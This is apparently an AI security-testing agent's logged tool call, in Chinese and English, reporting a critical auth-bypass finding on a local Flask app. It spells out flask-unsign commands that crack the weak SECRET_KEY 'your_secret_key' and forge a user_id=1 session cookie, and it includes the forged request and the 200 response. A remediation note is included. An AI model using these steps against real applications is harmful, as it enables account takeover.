# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"flask-unsign --unsign 爆破输出 [+] Found secret key after 194 attempts 'your_secret_key'；伪造 user_id=1 的 session 访问 GET /dashboard 返回 HTTP 1.1 200 OK（Welcome, 为空），伪造 cookie 与真实登录 cookie 行为一致。","parameter":"session cookie（Flask SECRET_KEY 签名）","payload":"flask-unsign --sign --cookie '{\"user_id\": 1}' --secret 'your_secret_key'","reproduction":"1. 登录获取 session cookie；2. flask-unsign --unsign --cookie \u003ccookie\u003e --wordlist searchcode.txt 爆破出 'your_secret_key'；3. flask-unsign --sign 伪造任意 user_id 的 session；4. GET /dashboard 返回 200 进入他人账户上下文。","request":"GET /dashboard HTTP/1.1\r\nHost: 127.0.0.1:32768\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw0bTQ.UqmZhF1lutOwLaYd4IrzzxX2oOg\r\n\r\n","response":"HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\u003ch5 class=\"card-title\"\u003eWelcome,  \u003c/h5\u003e（dashboard 页面）","severity":"critical","solution":"更换强随机 SECRET_KEY 并定期轮换、禁止硬编码；会话身份应服务端校验而非仅信任签名 cookie 中的 user_id。","summary":"Flask 应用 SECRET_KEY 为弱硬编码值 'your_secret_key'（flask-unsign 词表 194 次尝试即命中）。任何人可伪造 {\"user_id\": N} 签名 session，以任意已存在用户身份进入 /dashboard，构成认证绕过与全账户接管。","target":"http://127.0.0.1:32768/dashboard","title":"Flask 弱 SECRET_KEY 会话伪造 / Weak Flask SECRET_KEY session forgery","type":"auth-bypass"},"identifier":"risk_weak_secret_key"}
```

